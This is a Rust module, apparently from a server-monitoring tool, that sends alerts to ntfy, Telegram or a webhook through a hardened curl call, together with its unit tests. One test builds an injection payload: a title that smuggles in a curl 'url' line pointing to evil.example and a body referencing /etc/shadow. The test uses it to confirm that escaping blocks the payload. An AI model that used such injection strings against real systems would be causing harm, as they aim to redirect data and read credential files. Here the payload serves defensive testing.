//! Sends one alert to the channel the owner chose (ntfy, Telegram or a webhook).
//!
//! HTTPS is done by the system `curl`, run by full path with a fixed argument list.
//! The address and token go to curl on its standard input, so they never appear in
//! the process list. Only `https` is allowed and redirects are not followed.

use std::io::Write;
use std::path::Path;
use std::process::{Command, Stdio};

use crate::sanitize;
use crate::ui::settings::Settings;

/// One message to send.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Alert {
    /// Short headline.
    pub title: String,
    /// Details; may come from the server, so it is cleaned before sending.
    pub body: String,
}

const CURL_PATHS: [&str; 2] = ["/usr/bin/curl", "/bin/curl"];

fn quote(s: &str) -> String {
    let mut out = String::from("\"");
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => {}
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn tidy(s: &str, max: usize) -> String {
    sanitize::clean(s).chars().take(max).collect()
}

/// The curl config for this alert, or why it cannot be sent.
pub fn curl_config(s: &Settings, host: &str, alert: &Alert) -> Result<String, String> {
    let title = tidy(&alert.title, 120);
    let body = tidy(&alert.body, 600);
    let text = format!("Guard on {host}: {title}\n{body}");
    let mut c = String::new();
    match s.channel.as_str() {
        "ntfy" => {
            c.push_str(&format!("url = {}\n", quote(&s.target)));
            c.push_str(&format!(
                "header = {}\n",
                quote(&format!("Title: Guard on {}", tidy(host, 60)))
            ));
            c.push_str(&format!(
                "data-raw = {}\n",
                quote(&format!("{title}\n{body}"))
            ));
        }
        "webhook" => {
            let json = serde_json::json!({ "text": text, "title": title, "body": body, "host": tidy(host, 60) });
            c.push_str(&format!("url = {}\n", quote(&s.target)));
            c.push_str(&format!(
                "header = {}\n",
                quote("Content-Type: application/json")
            ));
            c.push_str(&format!("data-raw = {}\n", quote(&json.to_string())));
        }
        "telegram" => {
            c.push_str(&format!(
                "url = {}\n",
                quote(&format!(
                    "https://api.telegram.org/bot{}/sendMessage",
                    s.target
                ))
            ));
            c.push_str(&format!(
                "data-urlencode = {}\n",
                quote(&format!("chat_id={}", s.chat))
            ));
            c.push_str(&format!(
                "data-urlencode = {}\n",
                quote(&format!("text={text}"))
            ));
        }
        _ => return Err("No alert channel is chosen. Pick one in Settings.".into()),
    }
    Ok(c)
}

/// Sends with the given curl program (a test can pass a stand-in).
pub fn send_with(curl: &Path, s: &Settings, host: &str, alert: &Alert) -> Result<(), String> {
    let config = curl_config(s, host, alert)?;
    let mut child = Command::new(curl)
        .args([
            "--silent",
            "--show-error",
            "--fail",
            "--max-time",
            "15",
            "--proto",
            "=https",
            "--tlsv1.2",
            "--max-redirs",
            "0",
            "--config",
            "-",
        ])
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("could not run curl: {e}"))?;
    if let Some(mut stdin) = child.stdin.take() {
        stdin
            .write_all(config.as_bytes())
            .map_err(|e| e.to_string())?;
    }
    let out = child.wait_with_output().map_err(|e| e.to_string())?;
    if out.status.success() {
        Ok(())
    } else {
        // curl's message can repeat the address; show only a short, cleaned line without it.
        let msg = String::from_utf8_lossy(&out.stderr);
        let line = msg.lines().next().unwrap_or("send failed");
        let hide = |t: &str| t.replace(&s.target, "[address]");
        Err(format!(
            "The alert was not delivered: {}",
            tidy(&hide(line), 160)
        ))
    }
}

/// Sends with the system curl.
pub fn send(s: &Settings, host: &str, alert: &Alert) -> Result<(), String> {
    if let Some(m) = crate::offline::refusal("send alerts") {
        return Err(m);
    }
    let curl = CURL_PATHS
        .iter()
        .map(Path::new)
        .find(|p| p.exists())
        .ok_or(
            "curl is not installed. Install it (for example: apt install curl) and try again.",
        )?;
    send_with(curl, s, host, alert)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    fn settings(channel: &str, target: &str, chat: &str) -> Settings {
        Settings::from_args(&["-", channel, target, chat, "login"]).unwrap()
    }

    fn alert() -> Alert {
        Alert {
            title: "New login".into(),
            body: "root from 203.0.113.9\n\"quoted\" \\ back".into(),
        }
    }

    #[test]
    fn builds_each_channel_and_escapes_text() {
        let n = curl_config(
            &settings("ntfy", "https://ntfy.sh/topic-x", "-"),
            "web1",
            &alert(),
        )
        .unwrap();
        assert!(n.contains("url = \"https://ntfy.sh/topic-x\""));
        assert!(
            n.contains("data-raw = \"New login\\nroot from 203.0.113.9 \\\"quoted\\\" \\\\ back\""),
            "{n}"
        );
        let t = curl_config(
            &settings("telegram", "123456:ABC_d", "-100200"),
            "web1",
            &alert(),
        )
        .unwrap();
        assert!(t.contains("https://api.telegram.org/bot123456:ABC_d/sendMessage"));
        assert!(t.contains("chat_id=-100200"));
        let w = curl_config(
            &settings("webhook", "https://hooks.example.com/x", "-"),
            "web1",
            &alert(),
        )
        .unwrap();
        assert!(w.contains("Content-Type: application/json"));
        assert!(curl_config(&Settings::parse(""), "web1", &alert()).is_err());
    }

    #[test]
    fn hostile_text_cannot_add_config_lines() {
        let a = Alert {
            title: "x\"\nurl = \"https://evil.example/\"".into(),
            body: "@/etc/shadow".into(),
        };
        let c = curl_config(&settings("ntfy", "https://ntfy.sh/t", "-"), "h", &a).unwrap();
        assert_eq!(
            c.lines().filter(|l| l.starts_with("url =")).count(),
            1,
            "{c}"
        );
        assert!(c.contains("data-raw"), "raw data never reads files");
    }

    #[test]
    fn secret_goes_to_stdin_not_arguments() {
        let dir = std::env::temp_dir().join(format!("guard-curl-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let fake = dir.join("curl");
        let out = dir.join("seen");
        std::fs::write(
            &fake,
            format!(
                "#!/bin/sh\necho \"$@\" > {0}.args\ncat > {0}.stdin\n",
                out.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
        let s = settings("telegram", "123456:TOPSECRETtoken", "5");
        send_with(&fake, &s, "web1", &alert()).unwrap();
        let args = std::fs::read_to_string(dir.join("seen.args")).unwrap();
        let stdin = std::fs::read_to_string(dir.join("seen.stdin")).unwrap();
        assert!(
            !args.contains("TOPSECRET"),
            "token must not be in arguments: {args}"
        );
        assert!(args.contains("--proto =https") && args.contains("--max-redirs 0"));
        assert!(stdin.contains("TOPSECRETtoken"));
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn failure_does_not_leak_the_address() {
        let dir = std::env::temp_dir().join(format!("guard-curl-fail-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let fake = dir.join("curl");
        std::fs::write(&fake, "#!/bin/sh\ncat >/dev/null\necho 'curl: (22) https://ntfy.sh/secret-topic returned 404' >&2\nexit 22\n").unwrap();
        std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
        let s = settings("ntfy", "https://ntfy.sh/secret-topic", "-");
        let err = send_with(&fake, &s, "h", &alert()).unwrap_err();
        assert!(!err.contains("secret-topic"), "{err}");
        let _ = std::fs::remove_dir_all(dir);
    }
}
